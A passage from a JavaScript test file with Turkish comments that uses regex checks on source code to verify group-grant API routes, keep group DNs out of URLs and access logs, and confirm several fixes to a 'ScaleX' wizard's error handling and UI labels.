  assert.match(LOGX, /router\.delete\(\s*'\/manage\/restrictions\/:id\/group-grants'/);
  assert.match(LOGX, /restrictions\.addGroupGrant\(/);
  assert.match(LOGX, /restrictions\.removeGroupGrant\(/);
});

test("INFRA: grup DN'i URL'e DEGIL govdeye konur", () => {
  // DN virgul/esittir/bosluk icerir; URL'e koymak hem kacis sorunu cikarir hem de
  // grup adlarini erisim loglarina yazardi.
  const LOGX = codeOnly(read('server/logx/v2/index.cjs'));
  assert.match(LOGX, /group-grants'[\s\S]{0,200}?req\.body\?\.groupDn/);
  assert.ok(!/group-grants\/:groupDn/.test(LOGX), 'DN yol parametresi olmamali');
});

// ── CIKMAZDAN CIKIS ─────────────────────────────────────────────────────────

test('UI: dogrulama hatasindan ISLEM adimina donulebilir', () => {
  // `done`dan geri donus yoktu; tek cikis tum sihirbazi (KESIF DAHIL) bastan
  // yapmakti. Portal girdiyi zaten dogruladigi icin buraya dusen hatalar playbook
  // kaynaklidir — kullanici ayni girdiyi tekrar girip ayni hatayi alirdi.
  const PAGE = codeOnly(read('src/components/scalex/ScaleXPage.tsx'));
  // `sonuc`: gosterilen sonuc (izleyiciden ya da tam cikti isteginden; bkz. ScaleXPage).
  assert.match(norm(PAGE), /sonuc\?\.stage === "validation"/);
  assert.match(PAGE, /İşlem adımına dön/);
});

test('UI: bos dogrulama hatasi bos paragraf birakmiyor', () => {
  const PANEL = codeOnly(read('src/components/scalex/steps/ScaleXResultPanel.tsx'));
  assert.match(PANEL, /result\.validationError \|\|/, 'null durumunda bir sey yazmali');
});

test('UI: `apply` modu da ACIKCA etiketleniyor (yalnizca dry_run rozet tasiyordu)', () => {
  const PREVIEW = codeOnly(read('src/components/scalex/steps/PreviewStep.tsx'));
  assert.match(PREVIEW, /Uygulanacak — değişiklik yapılır/);
});

test("UI: panelden geri alma onceki islemin BANNER'ini temizler", () => {
  const PAGE = codeOnly(read('src/components/scalex/ScaleXPage.tsx'));
  const fn = PAGE.slice(PAGE.indexOf('function restoreFromPanel'));
  const body = fn.slice(0, fn.indexOf('setStep("preview")'));
  // Banner temizligi `resetRunState()`e tasindi — orada onceki calistirmanin TUM
  // izleri (sonuc paneli, saglik satirlari, is takibi) birlikte temizleniyor.
  // Yalnizca banner'i temizlemek yetmiyordu: eski `runResult` ve `health` ekranda
  // kaliyordu (bkz. U13b).
  assert.match(body, /resetRunState\(\)/, 'onceki islemin izleri temizlenmiyor');
  const reset = PAGE.slice(
    PAGE.indexOf('function resetRunState()'),
    PAGE.indexOf('function restart()')
  );
  assert.match(norm(reset), /setError\(null\); setNotice\(null\)/, 'banner temizligi kaybolmus');
  assert.match(body, /setOperationTouched\(true\)/, 'geri tusu bos form gostermemeli');
});
